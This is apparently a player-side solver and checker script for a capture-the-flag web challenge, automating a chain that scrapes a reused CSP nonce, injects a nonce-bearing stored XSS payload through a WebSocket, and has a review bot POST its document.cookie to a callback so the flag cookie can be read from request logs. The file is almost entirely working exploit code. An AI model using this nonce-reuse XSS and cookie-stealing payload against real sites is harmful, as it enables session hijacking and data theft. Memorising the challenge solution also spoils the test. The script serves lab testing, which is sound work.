#!/usr/bin/env python3
"""Independent player-side test for the original Cursed Stale Policy chain."""
import json
import os
import re
import time
import urllib.request

import websocket

BASE = os.environ.get("TARGET_URL", "http://cursed-target:8000").rstrip("/")
EXPECTED = os.environ["EXPECTED_FLAG"]


def get(path):
    request = urllib.request.Request(BASE + path)
    with urllib.request.urlopen(request, timeout=15) as response:
        return response.status, response.headers, response.read().decode("utf-8", "replace")


def receive_json(ws, timeout=2):
    ws.settimeout(timeout)
    try:
        return json.loads(ws.recv())
    except websocket.WebSocketTimeoutException:
        return None


def main():
    if not re.fullmatch(r"TTP\\{[a-z2-7]{16}\\}", EXPECTED):
        raise SystemExit("Expected per-instance Flag has an invalid format")

    print("[1/6] Inspect the public CSP response")
    status, first_headers, body = get("/")
    assert status == 200 and "CSP Evaluator" in body
    first_policy = first_headers.get("Content-Security-Policy")
    assert first_policy and "script-src" in first_policy

    print("[2/6] Compare the policy on a second page")
    status, second_headers, _ = get("/guidelines")
    assert status == 200
    assert second_headers.get("Content-Security-Policy") == first_policy
    nonce_match = re.search(r"'nonce-([^']+)'", first_policy)
    assert nonce_match, "CSP response did not contain a nonce"
    nonce = nonce_match.group(1)

    print("[3/6] Connect to the public WebSocket interface")
    ws_url = BASE.replace("http://", "ws://", 1) + "/ws"
    ws = websocket.create_connection(ws_url, timeout=10)
    ws.send(json.dumps({"type": "fetch_default_csp"}))
    deadline = time.monotonic() + 10
    while time.monotonic() < deadline:
        message = receive_json(ws, 2)
        if message and message.get("type") == "default_csp":
            assert message.get("payload") == first_policy
            break
    else:
        raise AssertionError("WebSocket did not return the default CSP policy")

    print("[4/6] Submit a nonce-bearing review payload")
    # The review browser is assigned a non-HttpOnly Flag cookie. The submitted
    # page sends its cookie string as JSON to the same-origin callback.
    # Synchronous XHR ensures the request finishes before the bot closes its page.
    payload = (
        f'<script nonce="{nonce}">'
        "var review = new XMLHttpRequest();"
        "review.open('POST','/callback',false);"
        "review.setRequestHeader('Content-Type','application/json');"
        "review.send(JSON.stringify({cookies:document.cookie}));"
        "</script>"
    )
    ws.send(json.dumps({"type": "trigger_xss", "payload": payload}))

    print("[5/6] Wait for the review browser and inspect Request History")
    deadline = time.monotonic() + 60
    recovered = None
    while time.monotonic() < deadline:
        ws.send(json.dumps({"type": "fetch_logs"}))
        message = receive_json(ws, 2)
        if not message or message.get("type") != "update_logs":
            continue
        for entry in message.get("payload", []):
            data = entry.get("data")
            if isinstance(data, dict):
                cookies = data.get("cookies", "")
                if isinstance(cookies, str) and "flag=" in cookies:
                    recovered = cookies
                    break
        if recovered:
            break

    assert recovered, "No JSON callback containing the review browser cookie was recorded"
    assert EXPECTED in recovered, "The callback body did not contain the exact instance Flag"

    print("[6/6] Exact per-instance Flag recovered through the original cookie-to-JSON path")
    print("PASS: stale CSP nonce -> stored XSS -> cookie access -> POST callback JSON -> Request History")
    ws.close()


if __name__ == "__main__":
    main()
